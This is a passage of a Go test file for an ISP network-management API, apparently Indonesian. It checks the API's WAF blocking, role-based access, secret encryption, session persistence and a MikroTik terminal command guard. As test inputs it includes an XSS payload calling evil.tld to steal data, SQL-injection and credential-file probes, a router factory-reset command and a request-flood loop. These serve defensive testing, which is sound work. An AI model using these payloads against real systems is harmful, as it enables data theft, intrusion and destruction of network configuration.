	InitDBWithDSN("./netguard.db?_pragma=busy_timeout(5000)&_pragma=journal_mode(WAL)")
	defer DB.Close()
	_, err := DB.Exec("INSERT INTO settings (key, value) VALUES ('admin_pass', 'rois_admin') ON CONFLICT(key) DO UPDATE SET value = 'rois_admin'")
	if err != nil {
		t.Fatalf("failed: %v", err)
	}
	_, _ = DB.Exec("INSERT INTO settings (key, value) VALUES ('admin_user', 'admin') ON CONFLICT(key) DO UPDATE SET value = 'admin'")
	var val string
	DB.QueryRow("SELECT value FROM settings WHERE key = 'admin_pass'").Scan(&val)
	if val != "rois_admin" {
		t.Fatalf("expected admin_pass 'rois_admin', got '%s'", val)
	}
	t.Logf("✅ netguard.db admin_pass is confirmed: %s", val)
}

func TestWAFShield_BlocksMaliciousRequests(t *testing.T) {
	r, _ := setupTestEnv(t)

	// 1. Scanner / Attack tool User-Agent (sqlmap) harus diblokir 403 Forbidden
	req1, _ := http.NewRequest("GET", "/api/v1/auth/check", nil)
	req1.Header.Set("User-Agent", "sqlmap/1.5.2#stable")
	req1.RemoteAddr = "192.168.100.201:1234"
	w1 := httptest.NewRecorder()
	r.ServeHTTP(w1, req1)
	if w1.Code != http.StatusForbidden || !strings.Contains(w1.Body.String(), "SECURITY ALERT") {
		t.Fatalf("expected 403 Forbidden for sqlmap, got %d %s", w1.Code, w1.Body.String())
	}

	// 2. Scanner nikto
	req2, _ := http.NewRequest("GET", "/api/v1/auth/check", nil)
	req2.Header.Set("User-Agent", "Mozilla/5.00 (Nikto/2.1.6)")
	req2.RemoteAddr = "192.168.100.202:1234"
	w2 := httptest.NewRecorder()
	r.ServeHTTP(w2, req2)
	if w2.Code != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for nikto, got %d %s", w2.Code, w2.Body.String())
	}

	// 3. Path Traversal probe (/.env, /etc/passwd) harus diblokir 403 Forbidden
	req3, _ := http.NewRequest("GET", "/.env", nil)
	req3.Header.Set("User-Agent", "Mozilla/5.0")
	req3.RemoteAddr = "192.168.100.203:1234"
	w3 := httptest.NewRecorder()
	r.ServeHTTP(w3, req3)
	if w3.Code != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for /.env, got %d %s", w3.Code, w3.Body.String())
	}

	// 4. Header Keamanan OWASP harus terpasang pada request normal
	req4, _ := http.NewRequest("GET", "/api/v1/auth/check", nil)
	req4.Header.Set("User-Agent", "Mozilla/5.0")
	req4.RemoteAddr = "192.168.100.204:1234"
	w4 := httptest.NewRecorder()
	r.ServeHTTP(w4, req4)
	if w4.Header().Get("X-Frame-Options") != "DENY" {
		t.Fatalf("expected X-Frame-Options: DENY, got %s", w4.Header().Get("X-Frame-Options"))
	}
	if w4.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("expected X-Content-Type-Options: nosniff, got %s", w4.Header().Get("X-Content-Type-Options"))
	}
}

func TestGatewayDetectionAndBackupExportImport(t *testing.T) {
	r, _ := setupTestEnv(t)
	token := getAuthToken(t, r, "192.168.100.99:3333")

	// 1. Test Gateway Detection
	reqGW, _ := http.NewRequest("GET", "/api/v1/mikrotik/detect-gateway", nil)
	reqGW.Header.Set("Authorization", "Bearer "+token)
	reqGW.RemoteAddr = "192.168.100.99:3333"
	wGW := httptest.NewRecorder()
	r.ServeHTTP(wGW, reqGW)
	if wGW.Code != http.StatusOK || !strings.Contains(wGW.Body.String(), "suggested_ips") {
		t.Fatalf("detect gateway failed: %d %s", wGW.Code, wGW.Body.String())
	}

	// 2. Test Backup Export
	reqExport, _ := http.NewRequest("GET", "/api/v1/backup/export", nil)
	reqExport.Header.Set("Authorization", "Bearer "+token)
	reqExport.RemoteAddr = "192.168.100.99:3333"
	wExport := httptest.NewRecorder()
	r.ServeHTTP(wExport, reqExport)
	if wExport.Code != http.StatusOK || !strings.Contains(wExport.Body.String(), `"version":"1.0"`) {
		t.Fatalf("backup export failed: %d %s", wExport.Code, wExport.Body.String())
	}

	// 3. Test Backup Import
	var backupData map[string]interface{}
	if err := json.Unmarshal(wExport.Body.Bytes(), &backupData); err != nil {
		t.Fatalf("failed to parse exported backup: %v", err)
	}

	bodyImport, _ := json.Marshal(backupData)
	reqImport, _ := http.NewRequest("POST", "/api/v1/backup/import", bytes.NewBuffer(bodyImport))
	reqImport.Header.Set("Authorization", "Bearer "+token)
	reqImport.Header.Set("Content-Type", "application/json")
	reqImport.RemoteAddr = "192.168.100.99:3333"
	wImport := httptest.NewRecorder()
	r.ServeHTTP(wImport, reqImport)
	if wImport.Code != http.StatusOK || !strings.Contains(wImport.Body.String(), "berhasil dipulihkan") {
		t.Fatalf("backup import failed: %d %s", wImport.Code, wImport.Body.String())
	}
}

func TestRoleBasedAccessControlAndFinance(t *testing.T) {
	r, _ := setupTestEnv(t)

	// Helper to login and get token for a user
	loginAs := func(username, password, ip string) string {
		w := doReq(r, "POST", "/api/v1/auth/login", map[string]string{
			"username": username,
			"password": password,
		}, ip)
		if w.Code != http.StatusOK {
			t.Fatalf("login as %s failed: %d %s", username, w.Code, w.Body.String())
		}
		var res struct {
			Token string `json:"token"`
			Role  string `json:"role"`
		}
		_ = json.Unmarshal(w.Body.Bytes(), &res)
		if res.Token == "" {
			t.Fatalf("empty token for %s", username)
		}
		return res.Token
	}

	adminToken := loginAs("admin", "rois_admin", "192.168.100.10:1001")
	nocToken := loginAs("noc", "noc_admin", "192.168.100.11:1002")
	teknisiToken := loginAs("teknisi", "teknisi_admin", "192.168.100.12:1003")
	bendaharaToken := loginAs("bendahara", "bendahara_admin", "192.168.100.13:1004")

	// 1. NOC Role: All API Read or Read-Only!
	// NOC can read tickets (GET)
	reqNocGet, _ := http.NewRequest("GET", "/api/v1/tickets", nil)
	reqNocGet.Header.Set("Authorization", "Bearer "+nocToken)
	reqNocGet.RemoteAddr = "192.168.100.11:1002"
	wNocGet := httptest.NewRecorder()
	r.ServeHTTP(wNocGet, reqNocGet)
	if wNocGet.Code != http.StatusOK {
		t.Fatalf("expected 200 OK for NOC reading tickets, got %d %s", wNocGet.Code, wNocGet.Body.String())
	}

	// NOC MUST BE BLOCKED on POST /tickets (403 Forbidden - read-only)
	ticketBody, _ := json.Marshal(map[string]string{
		"title":    "FO Putus di Sanggrahan",
		"priority": "P0",
	})
	reqNocPost, _ := http.NewRequest("POST", "/api/v1/tickets", bytes.NewBuffer(ticketBody))
	reqNocPost.Header.Set("Authorization", "Bearer "+nocToken)
	reqNocPost.Header.Set("Content-Type", "application/json")
	reqNocPost.RemoteAddr = "192.168.100.11:1002"
	wNocPost := httptest.NewRecorder()
	r.ServeHTTP(wNocPost, reqNocPost)
	if wNocPost.Code != http.StatusForbidden || !strings.Contains(wNocPost.Body.String(), "READ-ONLY") {
		t.Fatalf("expected 403 Forbidden with READ-ONLY alert for NOC mutating tickets, got %d %s", wNocPost.Code, wNocPost.Body.String())
	}

	// 2. Teknisi Role: Can create tickets & handle PSB, but CANNOT access Invoices / Finance
	reqTeknisiTicket, _ := http.NewRequest("POST", "/api/v1/tickets", bytes.NewBuffer(ticketBody))
	reqTeknisiTicket.Header.Set("Authorization", "Bearer "+teknisiToken)
	reqTeknisiTicket.Header.Set("Content-Type", "application/json")
	reqTeknisiTicket.RemoteAddr = "192.168.100.12:1003"
	wTeknisiTicket := httptest.NewRecorder()
	r.ServeHTTP(wTeknisiTicket, reqTeknisiTicket)
	if wTeknisiTicket.Code != http.StatusCreated && wTeknisiTicket.Code != http.StatusOK {
		t.Fatalf("expected success for teknisi creating ticket, got %d %s", wTeknisiTicket.Code, wTeknisiTicket.Body.String())
	}

	// Teknisi trying to access /api/v1/invoices MUST BE BLOCKED (403 Forbidden)
	reqTeknisiInvoice, _ := http.NewRequest("GET", "/api/v1/invoices", nil)
	reqTeknisiInvoice.Header.Set("Authorization", "Bearer "+teknisiToken)
	reqTeknisiInvoice.RemoteAddr = "192.168.100.12:1003"
	wTeknisiInvoice := httptest.NewRecorder()
	r.ServeHTTP(wTeknisiInvoice, reqTeknisiInvoice)
	if wTeknisiInvoice.Code != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for teknisi accessing invoices, got %d %s", wTeknisiInvoice.Code, wTeknisiInvoice.Body.String())
	}

	// 3. Bendahara Role: Can access Invoices & Finance Report, but CANNOT mutate tickets
	reqBendaharaReport, _ := http.NewRequest("GET", "/api/v1/finance/report", nil)
	reqBendaharaReport.Header.Set("Authorization", "Bearer "+bendaharaToken)
	reqBendaharaReport.RemoteAddr = "192.168.100.13:1004"
	wBendaharaReport := httptest.NewRecorder()
	r.ServeHTTP(wBendaharaReport, reqBendaharaReport)
	if wBendaharaReport.Code != http.StatusOK || !strings.Contains(wBendaharaReport.Body.String(), "total_ppn_11") {
		t.Fatalf("expected 200 OK with PPN 11%% for bendahara finance report, got %d %s", wBendaharaReport.Code, wBendaharaReport.Body.String())
	}

	// Bendahara cannot create tickets
	reqBendaharaTicket, _ := http.NewRequest("POST", "/api/v1/tickets", bytes.NewBuffer(ticketBody))
	reqBendaharaTicket.Header.Set("Authorization", "Bearer "+bendaharaToken)
	reqBendaharaTicket.Header.Set("Content-Type", "application/json")
	reqBendaharaTicket.RemoteAddr = "192.168.100.13:1004"
	wBendaharaTicket := httptest.NewRecorder()
	r.ServeHTTP(wBendaharaTicket, reqBendaharaTicket)
	if wBendaharaTicket.Code != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for bendahara creating ticket, got %d %s", wBendaharaTicket.Code, wBendaharaTicket.Body.String())
	}

	// 4. Admin Role: User Management CRUD
	// Admin gets user list
	reqAdminUsers, _ := http.NewRequest("GET", "/api/v1/users", nil)
	reqAdminUsers.Header.Set("Authorization", "Bearer "+adminToken)
	reqAdminUsers.RemoteAddr = "192.168.100.10:1001"
	wAdminUsers := httptest.NewRecorder()
	r.ServeHTTP(wAdminUsers, reqAdminUsers)
	if wAdminUsers.Code != http.StatusOK || !strings.Contains(wAdminUsers.Body.String(), "Super Administrator") {
		t.Fatalf("expected 200 OK for admin viewing users, got %d %s", wAdminUsers.Code, wAdminUsers.Body.String())
	}

	// Non-admin (Bendahara) cannot access /api/v1/users
	reqNonAdminUsers, _ := http.NewRequest("GET", "/api/v1/users", nil)
	reqNonAdminUsers.Header.Set("Authorization", "Bearer "+bendaharaToken)
	reqNonAdminUsers.RemoteAddr = "192.168.100.13:1004"
	wNonAdminUsers := httptest.NewRecorder()
	r.ServeHTTP(wNonAdminUsers, reqNonAdminUsers)
	if wNonAdminUsers.Code != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for non-admin accessing user management, got %d %s", wNonAdminUsers.Code, wNonAdminUsers.Body.String())
	}
}

func TestSecurityAuditAndVirusPayloadDefense(t *testing.T) {
	r, _ := setupTestEnv(t)
	adminToken := getAuthToken(t, r, "192.168.100.50:1001")

	// Login sebagai teknisi & bendahara untuk uji RLS
	wTekLogin := doReq(r, "POST", "/api/v1/auth/login", map[string]string{"username": "teknisi", "password": "teknisi_admin"}, "192.168.100.51:1002")
	var tekResp struct{ Token string `json:"token"` }
	_ = json.Unmarshal(wTekLogin.Body.Bytes(), &tekResp)

	wBendLogin := doReq(r, "POST", "/api/v1/auth/login", map[string]string{"username": "bendahara", "password": "bendahara_admin"}, "192.168.100.52:1003")
	var bendResp struct{ Token string `json:"token"` }
	_ = json.Unmarshal(wBendLogin.Body.Bytes(), &bendResp)

	// 1. Uji Anti-XSS / Script Virus Injection di kolom judul/komentar tiket
	xssBody, _ := json.Marshal(map[string]interface{}{
		"title":     `<script>fetch('http://evil.tld/steal')</script>Gangguan`,
		"priority":  "P1",
		"device_id": "ODP-01",
	})
	reqXSS, _ := http.NewRequest("POST", "/api/v1/tickets", bytes.NewBuffer(xssBody))
	reqXSS.Header.Set("Authorization", "Bearer "+adminToken)
	reqXSS.Header.Set("Content-Type", "application/json")
	reqXSS.RemoteAddr = "192.168.100.50:1001"
	wXSS := httptest.NewRecorder()
	r.ServeHTTP(wXSS, reqXSS)
	if wXSS.Code != http.StatusCreated {
		t.Fatalf("expected 201 for escaped ticket, got %d %s", wXSS.Code, wXSS.Body.String())
	}
	if strings.Contains(wXSS.Body.String(), "<script>") {
		t.Fatalf("XSS VULNERABILITY: raw <script> tag was not escaped! body=%s", wXSS.Body.String())
	}

	// 2. Uji WAF terhadap malware / webshell path probes & query payloads
	maliciousPaths := []string{
		"/.env",
		"/.ssh/id_rsa",
		"/wp-login.php",
		"/xmlrpc.php",
		"/api/v1/stats?q=%3Cscript%3Ealert(1)%3C/script%3E",
		"/api/v1/stats?q=union%20select%20password%20from%20users",
		"/api/v1/stats?q=eval(base64_decode('xx'))",
	}
	for i, p := range maliciousPaths {
		reqMal, _ := http.NewRequest("GET", p, nil)
		reqMal.RemoteAddr = fmt.Sprintf("192.168.100.%d:5000", 150+i)
		wMal := httptest.NewRecorder()
		r.ServeHTTP(wMal, reqMal)
		if wMal.Code != http.StatusForbidden {
			t.Fatalf("WAF FAIL: malicious probe %q returned %d instead of 403", p, wMal.Code)
		}
	}

	// 3. Uji RLS & Password Masking: teknisi melihat /customers harus mendapat pppoe_pass ter-mask
	custBody, _ := json.Marshal(map[string]interface{}{
		"name": "Pelanggan Test Rahasia", "pppoe_user": "rahasia1", "pppoe_pass": "SuperSecret123",
	})
	reqAddC, _ := http.NewRequest("POST", "/api/v1/customers", bytes.NewBuffer(custBody))
	reqAddC.Header.Set("Authorization", "Bearer "+adminToken)
	reqAddC.Header.Set("Content-Type", "application/json")
	reqAddC.RemoteAddr = "192.168.100.50:1001"
	r.ServeHTTP(httptest.NewRecorder(), reqAddC)

	reqTekCust, _ := http.NewRequest("GET", "/api/v1/customers", nil)
	reqTekCust.Header.Set("Authorization", "Bearer "+tekResp.Token)
	reqTekCust.RemoteAddr = "192.168.100.51:1002"
	wTekCust := httptest.NewRecorder()
	r.ServeHTTP(wTekCust, reqTekCust)
	if wTekCust.Code != http.StatusOK {
		t.Fatalf("expected 200 for teknisi GET /customers, got %d", wTekCust.Code)
	}
	if strings.Contains(wTekCust.Body.String(), "SuperSecret123") {
		t.Fatalf("RLS FAIL: pppoe_pass leaked in plaintext to non-admin role!")
	}

	// 4. Uji RLS: bendahara tidak boleh membaca tabel tickets
	reqBendTick, _ := http.NewRequest("GET", "/api/v1/tickets", nil)
	reqBendTick.Header.Set("Authorization", "Bearer "+bendResp.Token)
	reqBendTick.RemoteAddr = "192.168.100.52:1003"
	wBendTick := httptest.NewRecorder()
	r.ServeHTTP(wBendTick, reqBendTick)
	if wBendTick.Code != http.StatusForbidden {
		t.Fatalf("RLS FAIL: bendahara should get 403 on GET /tickets, got %d", wBendTick.Code)
	}

	// 5. Uji Global Rate Limit Headers & Simulasi DDoS Flood
	if wTekCust.Header().Get("X-RateLimit-Limit") == "" || wTekCust.Header().Get("X-RateLimit-Remaining") == "" {
		t.Fatalf("expected X-RateLimit-* headers on API response")
	}

	// Simulasi banjir request (DDoS HTTP flood) dari satu IP penyerang sampai kena 429
	floodIP := "192.168.100.222:6000"
	got429 := false
	for i := 0; i < 160; i++ {
		reqFlood, _ := http.NewRequest("GET", "/api/v1/server-info", nil)
		reqFlood.RemoteAddr = floodIP
		wFlood := httptest.NewRecorder()
		r.ServeHTTP(wFlood, reqFlood)
		if wFlood.Code == http.StatusTooManyRequests {
			got429 = true
			break
		}
	}
	if !got429 {
		t.Fatalf("DDoS PROTECTION FAIL: 160 rapid requests did not trigger 429 rate limit")
	}
}

func TestSecurityUpgradesAES_SessionDB_TerminalBlacklist(t *testing.T) {
	r, _ := setupTestEnv(t)
	adminToken := getAuthToken(t, r, "192.168.100.70:1001")

	// 1. Uji AES-256-GCM at-rest untuk mikrotik_pass & masking GET /mikrotik/config
	wSaveCfg := doReq(r, "POST", "/api/v1/mikrotik/config", map[string]string{
		"host": "192.168.88.1", "port": "8728", "user": "admin", "pass": "MikroSecret99", "tls": "false",
	}, "192.168.100.70:1001")
	_ = wSaveCfg
	// Note: doReq tidak pasang auth header, jadi kirim pakai req manual dengan adminToken
	cfgBody, _ := json.Marshal(map[string]string{
		"host": "192.168.88.1", "port": "8728", "user": "admin", "pass": "MikroSecret99", "tls": "false",
	})
	reqSave, _ := http.NewRequest("POST", "/api/v1/mikrotik/config", bytes.NewBuffer(cfgBody))
	reqSave.Header.Set("Authorization", "Bearer "+adminToken)
	reqSave.Header.Set("Content-Type", "application/json")
	reqSave.RemoteAddr = "192.168.100.70:1001"
	wSave := httptest.NewRecorder()
	r.ServeHTTP(wSave, reqSave)
	if wSave.Code != http.StatusOK {
		t.Fatalf("expected 200 saving mikrotik config, got %d %s", wSave.Code, wSave.Body.String())
	}

	rawDBPass := GetSetting("mikrotik_pass", "")
	if !strings.HasPrefix(rawDBPass, "enc:v1:") || strings.Contains(rawDBPass, "MikroSecret99") {
		t.Fatalf("AT-REST FAIL: mikrotik_pass must be AES encrypted with enc:v1: prefix, got %q", rawDBPass)
	}
	if decryptSecret(rawDBPass) != "MikroSecret99" {
		t.Fatalf("AES DECRYPT FAIL: expected MikroSecret99, got %q", decryptSecret(rawDBPass))
	}

	reqGetCfg, _ := http.NewRequest("GET", "/api/v1/mikrotik/config", nil)
	reqGetCfg.Header.Set("Authorization", "Bearer "+adminToken)
	reqGetCfg.RemoteAddr = "192.168.100.70:1001"
	wGetCfg := httptest.NewRecorder()
	r.ServeHTTP(wGetCfg, reqGetCfg)
	if strings.Contains(wGetCfg.Body.String(), "MikroSecret99") {
		t.Fatalf("CONFIG LEAK: GET /mikrotik/config exposed plaintext password!")
	}

	// 2. Uji Persistensi Session di SQLite (hapus RAM cache -> session masih valid dari DB!)
	tokenMu.Lock()
	delete(activeSessions, adminToken)
	tokenMu.Unlock()

	reqCheck, _ := http.NewRequest("GET", "/api/v1/auth/check", nil)
	reqCheck.Header.Set("Authorization", "Bearer "+adminToken)
	reqCheck.RemoteAddr = "192.168.100.70:1001"
	wCheck := httptest.NewRecorder()
	r.ServeHTTP(wCheck, reqCheck)
	if wCheck.Code != http.StatusOK || !strings.Contains(wCheck.Body.String(), `"authenticated":true`) {
		t.Fatalf("SESSION PERSISTENCE FAIL: expected token valid from SQLite after cache clear, got %d %s", wCheck.Code, wCheck.Body.String())
	}

	// 3. Uji Pemblokiran Perintah Berbahaya di Web Terminal MikroTik
	badCmdBody, _ := json.Marshal(map[string]string{"command": "/system/reset-configuration no-defaults=yes"})
	reqBadCmd, _ := http.NewRequest("POST", "/api/v1/mikrotik/exec", bytes.NewBuffer(badCmdBody))
	reqBadCmd.Header.Set("Authorization", "Bearer "+adminToken)
	reqBadCmd.Header.Set("Content-Type", "application/json")
	reqBadCmd.RemoteAddr = "192.168.100.70:1001"
	wBadCmd := httptest.NewRecorder()
	r.ServeHTTP(wBadCmd, reqBadCmd)
	if wBadCmd.Code != http.StatusForbidden {
		t.Fatalf("TERMINAL GUARD FAIL: dangerous command should return 403, got %d %s", wBadCmd.Code, wBadCmd.Body.String())
	}

	// 4. Uji Backup Import tidak boleh menimpa admin_pass
	impBody, _ := json.Marshal(map[string]interface{}{
		"settings": map[string]string{"admin_pass": "hacked_pass", "noc_name": "PT Aman"},
	})
	reqImp, _ := http.NewRequest("POST", "/api/v1/backup/import", bytes.NewBuffer(impBody))
	reqImp.Header.Set("Authorization", "Bearer "+adminToken)
	reqImp.Header.Set("Content-Type", "application/json")
	reqImp.RemoteAddr = "192.168.100.70:1001"
	wImp := httptest.NewRecorder()
	r.ServeHTTP(wImp, reqImp)
	if wImp.Code != http.StatusOK {
		t.Fatalf("expected 200 on backup import, got %d", wImp.Code)
	}
	if GetSetting("admin_pass", "") == "hacked_pass" {
		t.Fatalf("BACKUP SECURITY FAIL: admin_pass was overwritten via backup import!")
	}
}
